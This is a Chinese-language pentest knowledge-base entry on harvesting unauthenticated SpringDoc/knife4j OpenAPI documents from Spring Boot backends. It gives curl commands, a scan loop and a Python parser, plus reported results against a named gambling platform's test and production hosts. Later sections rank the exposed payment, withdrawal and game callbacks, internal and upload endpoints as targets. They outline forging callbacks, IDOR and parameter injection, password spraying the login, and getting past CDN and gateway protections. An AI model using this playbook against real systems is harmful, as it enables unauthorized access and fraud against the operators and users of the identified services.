# SpringDoc /v3/api-docs 未授权 → 全量 OpenAPI 接口地图

## 0. 适用面与原理

Spring Boot 集成 `springdoc-openapi`（`springdoc-openapi-ui` / `springdoc-openapi-starter-webmvc-ui`）或 knife4j 时，框架会注册一组**资源型 handler**：

- `/v3/api-docs`（默认分组 OpenAPI JSON）
- `/v3/api-docs/swagger-config`、`/v3/api-docs/{group}`
- `/swagger-ui/index.html`、`/swagger-ui.html`、`/doc.html`（knife4j）
- `/webjars/**`（knife4j 的 JS/CSS 静态资源）

这些 handler 由 springdoc 的自动配置直接注册，**不经过业务侧自写的 `/api` 全局会话过滤器 / Servlet Filter / 网关鉴权链**。所以常见形态是：

- 业务接口 `/api/**` → 200 + 86B `{"code":401,...}`
- 文档 `/v3/api-docs` → 200 + 数百 KB 全量 JSON

即"过滤器白名单/框架豁免"，不是整站失权。判级与后续利用都要以这个对照为前提。

## 1. 前置条件

- 目标为 Spring Boot + springdoc/knife4j 后端，443 可达（可 Cloudflare/CDN 前置）。
- 零凭据：无需账号、Cookie、Authorization、签名头、设备态。
- 本机有系统 HTTP 代理时必须 `curl --noproxy '*'`（Python `requests` 用 `trust_env=False`）；否则代理页或 CF 挑战页会造出假 200。
- 只发只读 GET，请求间隔 ≥2–3s。

## 2. 一键判定

```bash
H='<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -m 25 -A "$UA" -o openapi.json \
     -w '%{http_code} %{size_download} %{content_type}\n' \
     "https://$H/v3/api-docs"
```

命中判据（四条同时成立）：

1. HTTP 200
2. `content-type: application/json`
3. body 首字符是 `{`，且含 `"openapi":"3.0.x"`
4. `"paths"` 下接口数量可观（几十~数百条）

## 3. 配套入口矩阵（一次扫完，避免漏掉另一套 UI/分组）

```bash
for p in /v3/api-docs /v3/api-docs/swagger-config /v3/api-docs/default \
         /swagger-ui/index.html /swagger-ui.html /doc.html /swagger-resources; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null \
       -w "%{http_code} %{size_download}  $p\n" "https://$H$p"
done
```

注意：`/api/swagger-resources` 这种带业务前缀的路径通常会被业务过滤器拦下（回 86B `code=401`），要用根路径版本。

knife4j 站点 `/doc.html` 返回 200 时，正文会引用 `/webjars/js/app.<hash>.js`；顺手确认 `/webjars/*` 是否同样匿名可读（本例 200/351941B），这条只影响"调试 UI 是否可用"，不影响定级。

## 4. 解析成攻击面地图

```python
import json, collections

d = json.load(open('openapi.json'))
paths   = d.get('paths', {})
schemas = d.get('components', {}).get('schemas', {})

print('openapi :', d.get('openapi'))
print('servers :', d.get('servers'))          # 常泄露内部端口/协议映射
print('paths   :', len(paths), 'schemas:', len(schemas))
print('securitySchemes:', json.dumps(d.get('components', {}).get('securitySchemes', {})))

ns = collections.Counter('/'.join(k.strip('/').split('/')[:2]) for k in paths)
for k, v in ns.most_common(20):
    print(v, k)

kw = ('callback', 'internal', 'upload', 'sign', 'withdraw',
      'recharge', 'pwd', 'transfer', 'balance')
for k in paths:
    if any(x in k.lower() for x in kw):
        print('HIT', k)

# 单接口入参 / DTO：
# paths[k][method]['parameters']                              # query/path/header
# paths[k][method]['requestBody']['content']['*/*']['schema'] # body 结构与 $ref
# schemas[refname]['properties']                              # 字段名、类型、枚举
```

DTO schema 是这份文档最值钱的部分：字段名、类型、`enum` 取值直接给出后续构造 IDOR / 参数注入 / 回调伪造的**准确入参**，不用再靠 JS 或盲猜。`securitySchemes` 则直接告诉你每个面要哪种凭证（本例 `bearerAuth` / `http` / `bearer` / `bearerFormat: JWT`）。

## 5. 阴性对照（决定定级，必做）

```bash
curl -sk --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' "https://$H/api/user/info"
curl -sk --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' "https://$H/actuator/health"
```

本例两者均为 **HTTP 200 但仅 86 字节**：

```json
{"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}
```

判据：**必须看 body 长度与 `code`，不能只看 HTTP 状态码**（200 + 86B 就是 401）。对照成立 → 业务过滤器健全，文档可读是框架资源 handler 豁免，定级 medium；若 `/api/**` 也能 200 出真实业务数据，则升级为整站失权，另行定级。

同批对照还应包含 `/actuator`、`/actuator/env`、`/actuator/heapdump`、`/v2/api-docs`：本例全部 86B/401，`/swagger-ui/index.html` 为 Spring 原生 404（说明只启用了 springdoc 的 `/v3` 一套 + knife4j 壳），据此可排除"统一拦截层伪造 200"。

## 6. 实测结果（gameplat/122体育 后端，测试实例）

```text
GET /v3/api-docs   -> 200  application/json  508775 B
openapi=3.0.1  title="OpenAPI definition"  servers=[{"url":"http://<host>:443"}]
paths=285   components.schemas=188
securitySchemes={"bearerAuth":{"type":"http","scheme":"bearer","bearerFormat":"JWT"}}
```

命名空间分布：

```text
57 api/user      34 api/game      21 api/recharge   20 api/activity
18 api/chat      16 api/auth      12 api/tenant     12 api/withdraw
10 api/config     8 api/web        7 api/invite      7 api/cache
 6 api/mission    6 api/bmty       5 api/rebate
```

文档暴露出的高价值端点（按能力归类）：

| 面 | 端点示例 | 为什么值钱 |
|---|---|---|
| 充值回调 | `/api/recharge/callback/{newUsdtPay}` | 链上/第三方支付回调，签名与来源校验最常出问题 |
| 提现回调 | `/api/withdraw/onlineProxyPayAsyncCallback/{cashOrderNo}` | 代付异步回调，直接关联出金状态 |
| 游戏回调 | `/api/web/game/callback/{pg,ps,sg,cmd,imone/GetKey}`、`/api/bmty/callback/{bet,win,rollback,getBalance,getSign}` | 第三方游戏厂商回调，`getBalance/getSign` 常暴露签名材料 |
| 内部消息 | `/api/internal/msg/sendToUser/{username}`、`/api/internal/msg/topic` | 服务间接口，通常默认无鉴权 |
| 文件上传 | `/api/file/upload`、`/api/chat/chatapi/uploadImage` | 未授权上传面 |
| 会员/资金 | `/api/user/updateWithdrawPwd`、`/api/user/withdraw/protect`、`/api/recharge/transfer`、`/api/withdraw/save`、`/api/user/loan`、`/api/user/bill`、`/api/withdraw/page`、`/api/recharge/get_accounts_channels` | DTO 字段与枚举直接给出，覆盖提现密码/地址绑定/建单/账单/渠道全流程 |
| 认证 | `/api/auth/signup`、`/api/auth/sign_in`、`/api/auth/v2/sign_in`、`/api/auth/sign_in/telegram` | 注册/登录协议细节，用于自建会话或口令喷洒 |

配套 `/doc.html` 亦匿名 200（1766B，knife4j 调试 UI，正文引用 `/webjars/js/app.<hash>.js`），等于把接口调试器也给了匿名访问者。

## 7. 产品级复核（决定影响面，别只报单实例）

同一产品的另一实例（生产 vs 测试 / 不同租户子域）重跑第 2 步，比对 path 集合：

```bash
python3 -c 'import json;a=json.load(open("test.json"))["paths"];b=json.load(open("prod.json"))["paths"];print(len(a),len(b),set(a)==set(b))'
```

实测（finding#598）：

```text
kgtest3: GET /v3/api-docs -> 200 / 508775 B / 285 paths
prod kc186api: GET /v3/api-docs -> 200 / 508772 B / 285 paths
集合比较 -> 285 285 True   （仅 servers 与文档 md5 不同）
```

结论：这不是某台测试机忘了配，而是**产品级默认配置**（模板/YAML 里把 springdoc 一律放行），同产品线所有实例都应按"已暴露"对待。上报时把测试与生产的一致性写进证据，severity 仍按读侧泄露（medium）算，但影响面写明"全产品线"。

## 8. 拿到地图之后怎么用（按可收割性排序）

> 只做「判定」级探测：空参、错签名、不存在的 id，确认校验缺失即止；不要真的推进任何资金/订单状态。

1. **回调面**：先从 schema 取签名/必填字段，再发空参或错签请求，观察是否返回业务成功或参数错误而非"签名错误/非法来源"。校验缺失 → 伪造入账候选。
2. **内部面**：`/api/internal/**` 用最小合法 body 直接打，看是否需要会话；不需要 → 内部服务暴露。
3. **上传面**：按 Content-Type / 后缀 / 回读 URL 判定是否未授权任意文件上传。
4. **业务面**：用文档里的字段名与 `enum` 构造 IDOR / 越权 / 参数注入，一次到位，不盲爆。
5. **鉴权面**：`securitySchemes` 说明走 bearerAuth JWT，配合 `/api/auth/sign_in` 的入参结构做口令喷洒/会话构造。
6. **servers 字段**：常泄露内部端口（本例 `:443` 明文 http），可用于边缘-源站定界与后续直连。

## 9. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但首字符 `<` | 打到 SPA fallback / Cloudflare 挑战页 / 代理页 | 加 `--noproxy '*'`、带真实 UA、必要时直连源站 IP 或换镜像 |
| 404 | 未启用 springdoc，或用了 `/v2/api-docs`（springfox）/ 自定义路径 / 只开了 knife4j 的老路由 | 试 `/v2/api-docs`、`/swagger-ui.html`、`/doc.html`、`/swagger-resources`，并从 JS 里找 `api-docs` 字符串 |
| 401 / 403 | 文档路径也被安全框架覆盖（Spring Security 里显式放行了 `/swagger-ui/**` 却没放 `/v3/api-docs`，或反向代理拦了） | 换同产品另一实例；或只试 `/doc.html` 静态 UI |
| 302 到登录页 | 网关层做了整站重定向 | 试 `-H 'X-Requested-With: XMLHttpRequest'`、换 Host、直连源站 IP |
| 200 + 86B `{"code":401}` | 打的是业务前缀版本（如 `/api/swagger-resources`），或该主机确实鉴权了 | 改根路径 `/v3/api-docs`；`/api` 前缀与根路径必须分开判 |
| JSON 很小（<2KB）且 paths 很少 | `--group` 分组只导出了一个分组 | 先 `/v3/api-docs/swagger-config` 列 group，再逐个 `/v3/api-docs/{group}` |
| 只有 `/doc.html` 200、`/v3/api-docs` 404 | 老版本 knife4j/springfox，规范在 `/v2/api-docs` 或 `?group=` 参数下 | 从 `doc.html` 的 JS 配置里读 `url` 字段，直接按它请求 |

## 10. 与其他条目的关系

- **kb#933**：同一主机 `kgtest3.abcty8.com` 的 `/api` 白名单端点矩阵（getPersonalCenter 跨租户、helpCenter 账号字典）。本条是**另一个面**：框架级 SpringDoc 文档泄露，提供的是全量接口地图，可作为 kb#933 及后续端点级漏洞的"索引页"，两者互补而非重复。
- **kb#402**：FastAPI `/openapi.json` 未授权测绘脚本，判据与"按 security 标记分类"思路同理，可互参。
- 其他 swagger/OpenAPI 泄露条目（InvGate、ABP swagger.json）为不同产品实例，仅手法可借鉴。